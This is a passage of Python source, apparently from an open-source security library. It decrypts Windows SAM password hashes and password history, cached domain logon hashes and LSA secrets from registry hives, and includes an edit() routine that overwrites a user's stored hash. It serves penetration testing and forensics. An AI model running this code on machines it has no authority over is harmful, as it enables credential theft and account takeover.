        key1 = [key[0] , key[1] , key[2] , key[3] , key[0] , key[1] , key[2]]
        key2 = [key[3] , key[0] , key[1] , key[2] , key[3] , key[0] , key[1]]
        if PY2:
            return transformKey(b''.join(key1)),transformKey(b''.join(key2))
        else:
            return transformKey(bytes(key1)),transformKey(bytes(key2))

    @staticmethod
    def decryptAES(key, value, iv=b'\x00'*16):
        plainText = b''
        if iv != b'\x00'*16:
            aes256 = AES.new(key,AES.MODE_CBC, iv)

        for index in range(0, len(value), 16):
            if iv == b'\x00'*16:
                aes256 = AES.new(key,AES.MODE_CBC, iv)
            cipherBuffer = value[index:index+16]
            # Pad buffer to 16 bytes
            if len(cipherBuffer) < 16:
                cipherBuffer += b'\x00' * (16-len(cipherBuffer))
            plainText += aes256.decrypt(cipherBuffer)

        return plainText
    
    @staticmethod
    def encryptAES(key, value, iv=b'\x00'*16):
        cipherText = b''
        if iv != b'\x00'*16:
            aes256 = AES.new(key,AES.MODE_CBC, iv)
        
        # Pad input to 16 bytes using PKCS7
        pad = 16 - (len(value) % 16)
        value += bytes([pad]*pad)
        
        for index in range(0, len(value), 16):
            if iv == b'\x00'*16:
                aes256 = AES.new(key,AES.MODE_CBC, iv)
            plainBuffer = value[index:index+16]
            cipherText += aes256.encrypt(plainBuffer)
        
        return cipherText


class OfflineRegistry:
    def __init__(self, hiveFile=None, isRemote=False, mode='r+b'):
        self.__hiveFile = hiveFile
        if self.__hiveFile is not None:
            self.__registryHive = winregistry.get_registry_parser(self.__hiveFile, isRemote, mode=mode)

    def enumKey(self, searchKey):
        parentKey = self.__registryHive.findKey(searchKey)

        if parentKey is None:
            return

        keys = self.__registryHive.enumKey(parentKey)

        return keys

    def enumValues(self, searchKey):
        key = self.__registryHive.findKey(searchKey)

        if key is None:
            return

        values = self.__registryHive.enumValues(key)

        return values

    def getValue(self, keyValue):
        value = self.__registryHive.getValue(keyValue)

        if value is None:
            return

        return value
    
    def setValue(self, keyValue, dataValue):
        value = self.__registryHive.setValue(keyValue, dataValue)

        if value is None:
            return
        
        return value

    def getClass(self, className):
        value = self.__registryHive.getClass(className)

        if value is None:
            return

        return value

    def finish(self):
        if self.__hiveFile is not None:
            # Remove temp file and whatever else is needed
            self.__registryHive.close()

class SAMHashes(OfflineRegistry):
    def __init__(self, samFile, bootKey, isRemote=False, history=False, printUserStatus=False,
                 perSecretCallback=lambda secret: _print_helper(secret), pwdLastSet=False, mode='r+b'):
        OfflineRegistry.__init__(self, samFile, isRemote, mode=mode)
        self.__samFile = samFile
        self.__hashedBootKey = b''
        self.__bootKey = bootKey
        self.__printUserStatus = printUserStatus
        self.__cryptoCommon = CryptoCommon()
        self.__itemsFound = {}
        self.__perSecretCallback = perSecretCallback
        self.__history = history
        self.__historyItems = []
        self.__pwdLastSet = pwdLastSet

    def binary_to_sid(self, binary_data, without_prefix=False):
        if len(binary_data) < 12:
            return ""

        if len(binary_data) == 12:
            if not without_prefix:
                rev = binary_data[0]
                authid = hexlify(binary_data[2:8]).decode().lstrip("0")
                sub = unpack("<L", binary_data[8:12])[0]
                return f"S-{rev}-{authid}-{sub}"
            else:
                sections = [binary_data[i:i + 4][::-1] for i in range(0, 12, 4)]
                decimals = [int.from_bytes(section, byteorder='big') for section in sections]
                return f"S-1-5-21-{decimals[0]}-{decimals[1]}-{decimals[2]}"

        if len(binary_data) > 12:
            rev = binary_data[0]
            authid = hexlify(binary_data[2:8]).decode().lstrip("0")
            sub = "-".join(map(str, unpack("<LLLL", binary_data[8:24])))
            rid = unpack("<L", binary_data[24:28])[0]
            return f"S-{rev}-{authid}-{sub}-{rid}"

        return ""

    def nt_time_to_datetime(self, nt_time):
        # NT Time is in 100-nanosecond intervals since 1601-01-01 (UTC)
        # The difference between 1601 and 1970 is 11644473600 seconds
        nt_time = int.from_bytes(nt_time, byteorder='little')  # Convert byte string to integer

        # datetime on windows can't handle negative timestamps (i.e. before 1970), therefore we must return the 0 time directly
        if nt_time == 0:
            return datetime(1601, 1, 1, 0, 0, 0)
        else:
            unix_time = (nt_time - 116444736000000000) // 10000000  # Convert to Unix time (seconds)
            return datetime.utcfromtimestamp(unix_time)

    def MD5(self, data):
        md5 = hashlib.new('md5')
        md5.update(data)
        return md5.digest()

    def getHBootKey(self):
        LOG.debug('Calculating HashedBootKey from SAM')
        QWERTY = b"!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\0"
        DIGITS = b"0123456789012345678901234567890123456789\0"

        F = self.getValue(ntpath.join(r'SAM\Domains\Account','F'))[1]

        domainData = DOMAIN_ACCOUNT_F(F)

        if domainData['Key0'][0:1] == b'\x01':
            samKeyData = SAM_KEY_DATA(domainData['Key0'])

            rc4Key = self.MD5(samKeyData['Salt'] + QWERTY + self.__bootKey + DIGITS)
            rc4 = ARC4.new(rc4Key)
            self.__hashedBootKey = rc4.encrypt(samKeyData['Key']+samKeyData['CheckSum'])

            # Verify key with checksum
            checkSum = self.MD5( self.__hashedBootKey[:16] + DIGITS + self.__hashedBootKey[:16] + QWERTY)

            if checkSum != self.__hashedBootKey[16:]:
                raise Exception('hashedBootKey CheckSum failed, Syskey startup password probably in use! :(')

        elif domainData['Key0'][0:1] == b'\x02':
            # This is Windows 2016 TP5 on in theory (it is reported that some W10 and 2012R2 might behave this way also)
            samKeyData = SAM_KEY_DATA_AES(domainData['Key0'])

            self.__hashedBootKey = self.__cryptoCommon.decryptAES(self.__bootKey,
                                                                  samKeyData['Data'][:samKeyData['DataLen']], samKeyData['Salt'])

    def __decryptHash(self, rid, cryptedHash, constant, newStyle = False):
        # Section 2.2.11.1.1 Encrypting an NT or LM Hash Value with a Specified Key
        # plus hashedBootKey stuff
        Key1,Key2 = self.__cryptoCommon.deriveKey(rid)

        Crypt1 = DES.new(Key1, DES.MODE_ECB)
        Crypt2 = DES.new(Key2, DES.MODE_ECB)

        if newStyle is False:
            rc4Key = self.MD5( self.__hashedBootKey[:0x10] + pack("<L",rid) + constant )
            rc4 = ARC4.new(rc4Key)
            key = rc4.encrypt(cryptedHash['Hash'])
        else:
            key = self.__cryptoCommon.decryptAES(self.__hashedBootKey[:0x10], cryptedHash['Hash'], cryptedHash['Salt'])[:16]

        decryptedHash = Crypt1.decrypt(key[:8]) + Crypt2.decrypt(key[8:])

        return decryptedHash
    
    def __encryptHash(self, rid, plaintextHash, salt, constant, newStyle = False):
        # Section 2.2.11.1.1 Encrypting an NT or LM Hash Value with a Specified Key
        # plus hashedBootKey stuff (as well)
        Key1,Key2 = self.__cryptoCommon.deriveKey(rid)

        Crypt1 = DES.new(Key1, DES.MODE_ECB)
        Crypt2 = DES.new(Key2, DES.MODE_ECB)

        key = Crypt1.encrypt(plaintextHash[:8]) + Crypt2.encrypt(plaintextHash[8:])

        if newStyle is False:
            rc4Key = self.MD5( self.__hashedBootKey[:0x10] + pack("<L",rid) + constant )
            rc4 = ARC4.new(rc4Key)
            encryptedHash = rc4.encrypt(key)
        else:
            encryptedHash = self.__cryptoCommon.encryptAES(self.__hashedBootKey[:0x10], key, salt)

        return encryptedHash

    def __unwrap_history_block(self, rid_int, block16):
        key1, key2 = self.__cryptoCommon.deriveKey(rid_int)
        crypt1 = DES.new(key1, DES.MODE_ECB)
        crypt2 = DES.new(key2, DES.MODE_ECB)
        return crypt1.decrypt(block16[:8]) + crypt2.decrypt(block16[8:16])

    def __decrypt_history_entries_aes(self, rid_int, entries):
        out = []
        key = self.__hashedBootKey[:0x10]
        for salt, enc in entries:
            if not enc or (len(enc) % 16) != 0:
                continue
            if not salt or len(salt) != 16:
                continue
            cipher = AES.new(key, AES.MODE_CBC, iv=salt)
            plain = cipher.decrypt(enc)
            for off in range(0, len(plain), 16):
                block = plain[off:off + 16]
                if len(block) < 16:
                    break
                out.append(self.__unwrap_history_block(rid_int, block))
        return out

    def __scan_v_for_aes_entries(self, vdata):
        entries = []
        length = len(vdata)
        offset = 0x100 if length > 0x200 else 0
        while offset + 20 <= length:
            salt = vdata[offset:offset + 16]
            data_len = int.from_bytes(vdata[offset + 16:offset + 20], 'little', signed=False)
            if data_len == 0 or data_len > 0x2000:
                offset += 4
                continue
            data_off = offset + 20
            if data_off + data_len > length or (data_len % 16) != 0:
                offset += 4
                continue
            enc = vdata[data_off:data_off + data_len]
            entries.append((salt, enc))
            offset = data_off + data_len
            if offset % 4:
                offset += (4 - (offset % 4))
        return entries

    def __decode_aes_history_block(self, rid_int, data, offset, length):
        if offset <= 0 or length <= 0:
            return []
        end = offset + length
        if end > len(data):
            return []

        blob = data[offset:end]
        if len(blob) < 24:
            return []

        try:
            record = SAM_HASH_AES(blob)
        except Exception:
            LOG.debug('Failed to parse SAM_HASH_AES history block at 0x%x (len=%d)', offset, length, exc_info=True)
            return []

        enc = record['Hash']
        if not enc:
            return []

        enc_len = len(enc) - (len(enc) % 16)
        if enc_len <= 0:
            return []

        enc = enc[:enc_len]
        return self.__decrypt_history_entries_aes(rid_int, [(record['Salt'], enc)])

    def __extract_local_history(self, rid_int, new_style, user_account):
        lm_const = b"LMPASSWORDHISTORY\0"
        nt_const = b"NTPASSWORDHISTORY\0"

        result = {'lm': [], 'nt': []}
        meta = user_account['Unknown15']
        data = user_account['Data']

        lm_offset = int.from_bytes(meta[0:4], 'little', signed=False)
        lm_length = int.from_bytes(meta[4:8], 'little', signed=False)
        nt_offset = int.from_bytes(meta[12:16], 'little', signed=False)
        nt_length = int.from_bytes(meta[16:20], 'little', signed=False)

        if not new_style:
            LOG.debug('Skipping old-style history for RID %d; RC4/DES path disabled', rid_int)
            return result

        lm_entries = self.__decode_aes_history_block(rid_int, data, lm_offset, lm_length)
        nt_entries = self.__decode_aes_history_block(rid_int, data, nt_offset, nt_length)

        if not lm_entries and lm_length:
            blob = data[lm_offset:lm_offset + lm_length]
            lm_entries = self.__decrypt_history_entries_aes(rid_int, self.__scan_v_for_aes_entries(blob))
        if not nt_entries and nt_length:
            blob = data[nt_offset:nt_offset + nt_length]
            nt_entries = self.__decrypt_history_entries_aes(rid_int, self.__scan_v_for_aes_entries(blob))

        # Windows stores NT history in the first slot and LM history in the second when
        # AES ("new style") protection is used, so swap before returning.
        result['lm'] = nt_entries
        result['nt'] = lm_entries

        if not result['lm'] and not result['nt'] and lm_length == 0 and nt_length == 0:
            fallback_entries = self.__scan_v_for_aes_entries(data)
            if fallback_entries:
                result['nt'] = self.__decrypt_history_entries_aes(rid_int, fallback_entries)

        return result
    
    def __replaceValue(self, obj, offset, value):
        obj = bytearray(obj)
        for i, v in enumerate(value):
            obj[offset + i] = v
        return bytes(obj)

    def dump(self):
        NTPASSWORD = b"NTPASSWORD\0"
        LMPASSWORD = b"LMPASSWORD\0"

        if self.__samFile is None:
            # No SAM file provided
            return

        LOG.info('Dumping local SAM hashes (uid:rid:lmhash:nthash)')
        self.getHBootKey()
        self.__historyItems = []

        usersKey = 'SAM\\Domains\\Account\\Users'

        # Enumerate all the RIDs
        rids = self.enumKey(usersKey)
        # Remove the Names item
        try:
            rids.remove('Names')
        except:
            pass

        F = self.getValue(ntpath.join(r'SAM\Domains\Account','F'))[1]
        domainData = DOMAIN_ACCOUNT_F(F)
        LockoutThreshold = domainData['LockoutThreshold']
        LockoutDuration = domainData['LockoutDuration']
        LockoutDurationMinutes = timedelta(microseconds=abs(LockoutDuration) // 10).total_seconds() / 60

        V = self.getValue(ntpath.join(r'SAM\Domains\Account','V'))[1]
        domainDataV = DOMAIN_ACCOUNT_V(V)
        system_sid = self.binary_to_sid(domainDataV['SystemSid'], without_prefix=True)

        groups_root = r'SAM\Domains\Builtin\Aliases'
        groups = OrderedDict()

        for entry in self.enumKey(groups_root):
            if not entry.startswith("00000"):
                continue

            data = self.getValue(ntpath.join(groups_root, entry, 'C'))[1]
            group_data = BUILTIN_GROUP_C(data)

            name_offset = group_data['NameOffset']
            name_length = group_data['NameLength']
            groupname = group_data['Data'][name_offset:name_offset + name_length].decode('utf-16')
            user_count = group_data['UserCount']

            groups[groupname] = {
                'Group Name': groupname,
                'User Count': user_count,
                'Members': []
            }

            try:
                new_offset = 0
                for _ in range(500):  # Check a maximum of 500 members
                    offset = group_data['UsersOffset'] + 52 + new_offset
                    entry_type = unpack("<L", data[offset:offset + 4])[0]

                    if entry_type in (257, 1281):
                        sid_length = 12 if entry_type == 257 else 28
                        sid = self.binary_to_sid(data[offset:offset + sid_length])
                        groups[groupname]['Members'].append(sid)
                        new_offset += sid_length

            except Exception:
                if not groups[groupname]['Members']:
                    groups[groupname]['Members'] = ['No users in this group']

        local_admins = [
            member.strip()
            for group in groups.values()
            if group['Group Name'] == 'Administrators'
            for member in group['Members']
            if member.strip()
        ]

        empty_lm_hex = hexlify(ntlm.LMOWFv1('', '')).decode('utf-8')
        empty_nt_hex = hexlify(ntlm.NTOWFv1('', '')).decode('utf-8')

        for rid in rids:
            disabled = locked_out = auto_locked = is_admin = False

            userAccountF = USER_ACCOUNT_F(self.getValue(ntpath.join(usersKey, rid, 'F'))[1])
            InvalidPWDCount = userAccountF['InvalidPWDCount']
            LastIncorrectPasswordTimestamp = userAccountF['LastIncorrectPasswordTimestamp']
            LastIncorrectPasswordTimestamp_datetime = self.nt_time_to_datetime(LastIncorrectPasswordTimestamp)
            UserNumber = userAccountF['UserNumber']
            user_sid = f"{system_sid}-{UserNumber}"

            is_admin = user_sid in local_admins
            locked = InvalidPWDCount >= LockoutThreshold

            if locked:  # Let's check if the LockoutDuration has passed.
                lockout_expiry_time = LastIncorrectPasswordTimestamp_datetime + timedelta(minutes=LockoutDurationMinutes)
                now = datetime.utcnow()
                locked = now < lockout_expiry_time  # Compare current time with lockout expiry

            grouped_data = userAccountF['GroupedData']
            disabled = bool(grouped_data & 0x0001)
            auto_locked = bool(grouped_data & 0x0400)
            locked_out = locked

            raw_v = self.getValue(ntpath.join(usersKey, rid, 'V'))[1]
            userAccount = USER_ACCOUNT_V(raw_v)
            rid = int(rid, 16)

            V = userAccount['Data']
            userName = V[userAccount['NameOffset']:userAccount['NameOffset'] + userAccount['NameLength']].decode('utf-16le')

            if userAccount['NTHashLength'] == 0:
                logging.debug('The account %s doesn\'t have hash information.' % userName)
                continue

            encNTHash = b''
            if V[userAccount['NTHashOffset']:][2:3] == b'\x01':
                # Old Style hashes
                newStyle = False
                if userAccount['LMHashLength'] == 20:
                    encLMHash = SAM_HASH(V[userAccount['LMHashOffset']:][:userAccount['LMHashLength']])
                if userAccount['NTHashLength'] == 20:
                    encNTHash = SAM_HASH(V[userAccount['NTHashOffset']:][:userAccount['NTHashLength']])
            else:
                # New Style hashes
                newStyle = True
                if userAccount['LMHashLength'] == 24:
                    encLMHash = SAM_HASH_AES(V[userAccount['LMHashOffset']:][:userAccount['LMHashLength']])
                encNTHash = SAM_HASH_AES(V[userAccount['NTHashOffset']:][:userAccount['NTHashLength']])

            LOG.debug('NewStyle hashes is: %s' % newStyle)
            if userAccount['LMHashLength'] >= 20:
                lmHash = self.__decryptHash(rid, encLMHash, LMPASSWORD, newStyle)
            else:
                lmHash = b''

            if encNTHash != b'':
                ntHash = self.__decryptHash(rid, encNTHash, NTPASSWORD, newStyle)
            else:
                ntHash = b''

            if lmHash == b'':
                lmHash = ntlm.LMOWFv1('','')
            if ntHash == b'':
                ntHash = ntlm.NTOWFv1('','')

            answer =  "%s:%d:%s:%s:::" % (userName, rid, hexlify(lmHash).decode('utf-8'), hexlify(ntHash).decode('utf-8'))

            if self.__pwdLastSet:
                if userAccountF['PasswordLastSetTimeStamp'] is not None:
                    pwdLastSet = self.nt_time_to_datetime(userAccountF['PasswordLastSetTimeStamp'])
                    # No datetime set, set value to 'never' to be consistent with NTDS parsing and output
                    if pwdLastSet == datetime(1601, 1, 1, 0, 0, 0):
                        pwdLastSet = 'never'
                else:
                    pwdLastSet = 'N/A'
                answer = f"{answer} (pwdLastSet={pwdLastSet})"
            if self.__printUserStatus is True:
                answer = f"{answer} (Enabled={'False' if disabled else 'True'}) (Locked={'True' if locked_out or auto_locked else 'False'}) (Admin={'True' if is_admin else 'False'})"

            self.__itemsFound[rid] = answer
            self.__perSecretCallback(answer)

            if self.__history:
                try:
                    history = self.__extract_local_history(rid, newStyle, userAccount)
                    lm_hist = history.get('lm', [])
                    nt_hist = history.get('nt', [])
                    while lm_hist and nt_hist and lm_hist[-1] == nt_hist[-1]:
                        lm_hist.pop()
                        nt_hist.pop()
                    LOG.debug('History lengths for %s (RID %d): lm=%d nt=%d', userName, rid,
                              len(lm_hist), len(nt_hist))
                    count = max(len(lm_hist), len(nt_hist))
                    for idx in range(count):
                        lm_val = lm_hist[idx] if idx < len(lm_hist) else b''
                        nt_val = nt_hist[idx] if idx < len(nt_hist) else b''
                        lm_hex = hexlify(lm_val).decode('utf-8') if lm_val else empty_lm_hex
                        nt_hex = hexlify(nt_val).decode('utf-8') if nt_val else empty_nt_hex
                        if lm_hex == empty_lm_hex and nt_hex == empty_nt_hex:
                            continue
                        history_line = f"{userName}_history{idx}:{rid}:{lm_hex}:{nt_hex}:::"
                        self.__historyItems.append(history_line)
                        self.__perSecretCallback(history_line)
                except Exception as exc:
                    LOG.error('SAM history parsing failed for RID %d: %s', rid, exc, exc_info=True)
    
    def edit(self, user, newNTHash, newLMHash=b''):
        NTPASSWORD = b"NTPASSWORD\0"
        LMPASSWORD = b"LMPASSWORD\0"

        if self.__samFile is None:
            # No SAM file provided
            return

        LOG.info('Editing local SAM hash for user "%s"' % user)
        self.getHBootKey()

        usersKey = 'SAM\\Domains\\Account\\Users'

        # Enumerate all the RIDs
        rids = self.enumKey(usersKey)
        # Remove the Names item
        try:
            rids.remove('Names')
        except:
            pass

        # Iterate through RIDs
        for rid in rids:
            userAccount = USER_ACCOUNT_V(self.getValue(ntpath.join(usersKey,rid,'V'))[1])
            _rid = rid
            rid = int(rid,16)

            V = userAccount['Data']

            userName = V[userAccount['NameOffset']:userAccount['NameOffset']+userAccount['NameLength']].decode('utf-16le')

            # Check for requested user
            if(userName.casefold() == user.casefold()):
                LOG.debug('Located rid for "%s": %d' % (user, rid))
            else:
                continue

            # User has no hash data
            if userAccount['NTHashLength'] == 0:
                logging.error('SAM hashes change for user %s failed. The account doesn\'t have hash information.' % userName)
                return
            
            # Retrieve old hashes to parse hash parameters and display values before the change
            encNTHash = b''
            if V[userAccount['NTHashOffset']:][2:3] == b'\x01':
                # Old Style hashes
                newStyle = False
                if userAccount['LMHashLength'] == 20:
                    encLMHash = SAM_HASH(V[userAccount['LMHashOffset']:][:userAccount['LMHashLength']])
                if userAccount['NTHashLength'] == 20:
                    encNTHash = SAM_HASH(V[userAccount['NTHashOffset']:][:userAccount['NTHashLength']])
            else:
                # New Style hashes
                newStyle = True
                if userAccount['LMHashLength'] == 24:
                    encLMHash = SAM_HASH_AES(V[userAccount['LMHashOffset']:][:userAccount['LMHashLength']])
                encNTHash = SAM_HASH_AES(V[userAccount['NTHashOffset']:][:userAccount['NTHashLength']])

            LOG.debug('NewStyle hashes is: %s' % newStyle)
            LOG.debug('LMHashLength: %d - NTHashLength: %d' % (userAccount['LMHashLength'], userAccount['NTHashLength']))
            if userAccount['LMHashLength'] >= 20:
                lmHash = self.__decryptHash(rid, encLMHash, LMPASSWORD, newStyle)
            else:
                lmHash = b''
                newLMHash = b''

            if encNTHash != b'':
                ntHash = self.__decryptHash(rid, encNTHash, NTPASSWORD, newStyle)
            else:
                ntHash = b''
                newNTHash = b''
            
            userChanged = False
            if newLMHash != b'':
                encLMHash['Hash'] = self.__encryptHash(rid, newLMHash, encLMHash['Salt'], LMPASSWORD, newStyle)
                if userAccount['LMHashLength'] != len(encLMHash.getData()):
                    LOG.error('Mistaching LM lengths received.')
                    LOG.info('User probably has an empty password. Unable to set new LM hash.')
                    LOG.debug('Received: %d - Expected: %d' % (userAccount['LMHashLength'], len(encLMHash.getData())))
                    newLMHash = b''
                    # Missing LM data is unlikely to be a failure scenario, keep going
                else:
                    userAccount['Data'] = self.__replaceValue(V, userAccount['LMHashOffset'], encLMHash.getData())
                    userChanged = True
            
            if newNTHash != b'':
                encNTHash['Hash'] = self.__encryptHash(rid, newNTHash, encNTHash['Salt'], NTPASSWORD, newStyle)
                if userAccount['NTHashLength'] != len(encNTHash.getData()):
                    LOG.error("Mistaching NT lengths received!")
                    LOG.info("User probably has an empty password. Unable to set new NT hash.")
                    LOG.debug(f"Received: {userAccount['NTHashLength']} - Expected: {len(encNTHash.getData())}")
                    # Missing NT data *is* a failure scenario, return
                    return
                userAccount['Data'] = self.__replaceValue(V, userAccount['NTHashOffset'], encNTHash.getData())
                userChanged = True
            
            if lmHash == b'':
                lmHash = ntlm.LMOWFv1('','')
            if ntHash == b'':
                ntHash = ntlm.NTOWFv1('','')
            
            LOG.info("Previous user hash: %s:%d:%s:%s:::" % (userName, rid, hexlify(lmHash).decode('utf-8'), hexlify(ntHash).decode('utf-8')))

            if userChanged:
                if self.setValue(ntpath.join(usersKey,_rid,'V'), userAccount.getData()) is None:
                    LOG.error('Failed to write new user hash to SAM hive.')
                    return
            else:
                LOG.info("Unable to change user hash, please ensure the target user already has a password set.")
            
            if newLMHash == b'':
                newLMHash = ntlm.LMOWFv1('', '')
            if newNTHash == b'':
                newNTHash = ntlm.NTOWFv1('', '')
            
            answer = "%s:%s:%s:%s:::" % (userName, rid, hexlify(newLMHash).decode('utf-8'), hexlify(newNTHash).decode('utf-8'))

            self.__itemsFound[rid] = answer
            self.__perSecretCallback(answer)

    def export(self, baseFileName, openFileFunc = None):
        if len(self.__itemsFound) > 0:
            items = sorted(self.__itemsFound)
            fileName = baseFileName+'.sam'
            fd = openFile(fileName, openFileFunc=openFileFunc)
            for item in items:
                fd.write(self.__itemsFound[item]+'\n')
            for line in self.__historyItems:
                fd.write(line+'\n')
            fd.close()
            return fileName

class LSASecrets(OfflineRegistry):
    UNKNOWN_USER = '(Unknown User)'
    class SECRET_TYPE:
        LSA = 0
        LSA_HASHED = 1
        LSA_RAW = 2
        LSA_KERBEROS = 3

    def __init__(self, securityFile, bootKey, remoteOps=None, isRemote=False, history=False,
                 perSecretCallback=lambda secretType, secret: _print_helper(secret),
                 systemHive=None, mode='r+b'):
        OfflineRegistry.__init__(self, securityFile, isRemote, mode=mode)
        self.__hashedBootKey = b''
        self.__bootKey = bootKey
        self.__LSAKey = b''
        self.__NKLMKey = b''
        self.__vistaStyle = True
        self.__cryptoCommon = CryptoCommon()
        self.__securityFile = securityFile
        self.__remoteOps = remoteOps
        self.__cachedItems = []
        self.__secretItems = []
        self.__perSecretCallback = perSecretCallback
        self.__history = history
        self.__systemHive = systemHive

    def MD5(self, data):
        md5 = hashlib.new('md5')
        md5.update(data)
        return md5.digest()

    def __sha256(self, key, value, rounds=1000):
        sha = hashlib.sha256()
        sha.update(key)
        for i in range(1000):
            sha.update(value)
        return sha.digest()

    def __decryptSecret(self, key, value):
        # [MS-LSAD] Section 5.1.2
        plainText = b''

        encryptedSecretSize = unpack('<I', value[:4])[0]
        value = value[len(value)-encryptedSecretSize:]

        key0 = key
        for i in range(0, len(value), 8):
            cipherText = value[:8]
            tmpStrKey = key0[:7]
            tmpKey = transformKey(tmpStrKey)
            Crypt1 = DES.new(tmpKey, DES.MODE_ECB)
            plainText += Crypt1.decrypt(cipherText)
            key0 = key0[7:]
            value = value[8:]
            # AdvanceKey
            if len(key0) < 7:
                key0 = key[len(key0):]

        secret = LSA_SECRET_XP(plainText)
        return secret['Secret']

    def __decryptHash(self, key, value, iv):
        hmac_md5 = HMAC.new(key,iv,MD5)
        rc4key = hmac_md5.digest()

        rc4 = ARC4.new(rc4key)
        data = rc4.encrypt(value)
        return data

    def __decryptLSA(self, value):
        if self.__vistaStyle is True:
            # ToDo: There could be more than one LSA Keys
            record = LSA_SECRET(value)
            tmpKey = self.__sha256(self.__bootKey, record['EncryptedData'][:32])
            plainText = self.__cryptoCommon.decryptAES(tmpKey, record['EncryptedData'][32:])
            record = LSA_SECRET_BLOB(plainText)
            self.__LSAKey = record['Secret'][52:][:32]

        else:
            md5 = hashlib.new('md5')
            md5.update(self.__bootKey)
            for i in range(1000):
                md5.update(value[60:76])
            tmpKey = md5.digest()
            rc4 = ARC4.new(tmpKey)
            plainText = rc4.decrypt(value[12:60])
            self.__LSAKey = plainText[0x10:0x20]

    def __getLSASecretKey(self):
        LOG.debug('Decrypting LSA Key')
        # Let's try the key post XP
        value = self.getValue('\\Policy\\PolEKList\\default')
        if value is None:
            LOG.debug('PolEKList not found, trying PolSecretEncryptionKey')
            # Second chance
            value = self.getValue('\\Policy\\PolSecretEncryptionKey\\default')
            self.__vistaStyle = False
            if value is None:
                # No way :(
                return None

        self.__decryptLSA(value[1])

    def __getNLKMSecret(self):
        LOG.debug('Decrypting NL$KM')
        value = self.getValue('\\Policy\\Secrets\\NL$KM\\CurrVal\\default')
        if value is None:
            raise Exception("Couldn't get NL$KM value")
        if self.__vistaStyle is True:
            record = LSA_SECRET(value[1])
            tmpKey = self.__sha256(self.__LSAKey, record['EncryptedData'][:32])
            self.__NKLMKey = self.__cryptoCommon.decryptAES(tmpKey, record['EncryptedData'][32:])
        else:
            self.__NKLMKey = self.__decryptSecret(self.__LSAKey, value[1])

    def __pad(self, data):
        if (data & 0x3) > 0:
            return data + (data & 0x3)
        else:
            return data

    def getServiceUser(self, svcName):
        LOG.debug(f'Retrieving {svcName}\'s user')
        winreg = winregistry.get_registry_parser(self.__systemHive, mode='rb')
        user = '(Unknown User)'
        try:
            currentControlSet = winreg.getValue('\\Select\\Current')[1]
            currentControlSet = "ControlSet%03d" % currentControlSet

            username = winreg.getValue('\\%s\\Services\\%s\\ObjectName' % (currentControlSet, svcName))
            if username is not None:
                user = username[1].decode('utf-16-le').rstrip('\x00')
        except:
            pass

        return user

    def dumpCachedHashes(self):
        if self.__securityFile is None:
            # No SECURITY file provided
            return

        LOG.info('Dumping cached domain logon information (domain/username:hash)')

        # Let's first see if there are cached entries
        values = self.enumValues('\\Cache')
        if values is None:
            # No cache entries
            return
        try:
            # Remove unnecessary value
            values.remove(b'NL$Control')
        except:
            pass

        iterationCount = 10240

        if b'NL$IterationCount' in values:
            values.remove(b'NL$IterationCount')

            record = self.getValue('\\Cache\\NL$IterationCount')[1]
            if record > 10240:
                iterationCount = record & 0xfffffc00
            else:
                iterationCount = record * 1024

        self.__getLSASecretKey()
        self.__getNLKMSecret()

        for value in values:
            LOG.debug('Looking into %s' % value.decode('utf-8'))
            record = NL_RECORD(self.getValue(ntpath.join('\\Cache',value.decode('utf-8')))[1])
            if record['IV'] != 16 * b'\x00':
            #if record['UserLength'] > 0:
                if record['Flags'] & 1 == 1:
                    # Encrypted
                    if self.__vistaStyle is True:
                        plainText = self.__cryptoCommon.decryptAES(self.__NKLMKey[16:32], record['EncryptedData'], record['IV'])
                    else:
                        plainText = self.__decryptHash(self.__NKLMKey, record['EncryptedData'], record['IV'])
                        pass
                else:
                    # Plain! Until we figure out what this is, we skip it
                    #plainText = record['EncryptedData']
                    continue
                encHash = plainText[:0x10]
                plainText = plainText[0x48:]
                userName = plainText[:record['UserLength']].decode('utf-16le')
                plainText = plainText[self.__pad(record['UserLength']) + self.__pad(record['DomainNameLength']):]
                domainLong = plainText[:self.__pad(record['DnsDomainNameLength'])].decode('utf-16le')
                timestamp = wintime.filetime_to_datetime(record['LastWrite'])

                if self.__vistaStyle is True:
                    answer = "%s/%s:$DCC2$%s#%s#%s: (%s)" % (domainLong, userName, iterationCount, userName, hexlify(encHash).decode('utf-8'), timestamp)
                else:
                    answer = "%s/%s:%s:%s: (%s)" % (domainLong, userName, hexlify(encHash).decode('utf-8'), userName, timestamp)

                self.__cachedItems.append(answer)
                self.__perSecretCallback(LSASecrets.SECRET_TYPE.LSA_HASHED, answer)

    def __printSecret(self, name, secretItem, isHistory=False):
        # Based on [MS-LSAD] section 3.1.1.4

        # First off, let's discard NULL secrets.
        if len(secretItem) == 0:
            LOG.debug('Discarding secret %s, NULL Data' % name)
            return

        # We might have secrets with zero
        if secretItem.startswith(b'\x00\x00'):
            LOG.debug('Discarding secret %s, all zeros' % name)
            return

        upperName = name.upper()

        LOG.info('%s ' % name)

        secret = ''

        if upperName.startswith('_SC_'):
            # Service name, a password might be there
            # Let's first try to decode the secret
            try:
                strDecoded = secretItem.decode('utf-16le')
            except:
                pass
            else:
                if isHistory:
                    # remove _SC_ prefix (4 chars) and _history suffix (8 characters)
                    name = name[4:-8]
                else:
                    # remove _SC_ prefix (4 chars)
                    name = name[4:]
                # We have to get the account the service
                # runs under
                if self.__systemHive:
                    secret = self.getServiceUser(name) + ':'
                elif hasattr(self.__remoteOps, 'getServiceAccount'):
                    account = self.__remoteOps.getServiceAccount(name)
                    if not account:
                        secret = self.UNKNOWN_USER + ':'
                    else:
                        secret =  "%s:" % account
                else:
                    # We don't support getting this info for local targets at the moment
                    secret = self.UNKNOWN_USER + ':'
                secret += strDecoded
        elif upperName.startswith('DEFAULTPASSWORD'):
            # defaults password for winlogon
            # Let's first try to decode the secret
            try:
                strDecoded = secretItem.decode('utf-16le')
            except:
                pass
            else:
                # We have to get the account this password is for
                if hasattr(self.__remoteOps, 'getDefaultLoginAccount'):
                    account = self.__remoteOps.getDefaultLoginAccount()
                    if account is None:
                        secret = self.UNKNOWN_USER + ':'
                    else:
                        secret = "%s:" % account
                else:
                    # We don't support getting this info for local targets at the moment
                    secret = self.UNKNOWN_USER + ':'
                secret += strDecoded
        elif upperName.startswith('ASPNET_WP_PASSWORD'):
            try:
                strDecoded = secretItem.decode('utf-16le')
            except:
                pass
            else:
                secret = 'ASPNET: %s' % strDecoded
        elif upperName.startswith('DPAPI_SYSTEM'):
            # Decode the DPAPI Secrets
            dpapi = DPAPI_SYSTEM(secretItem)
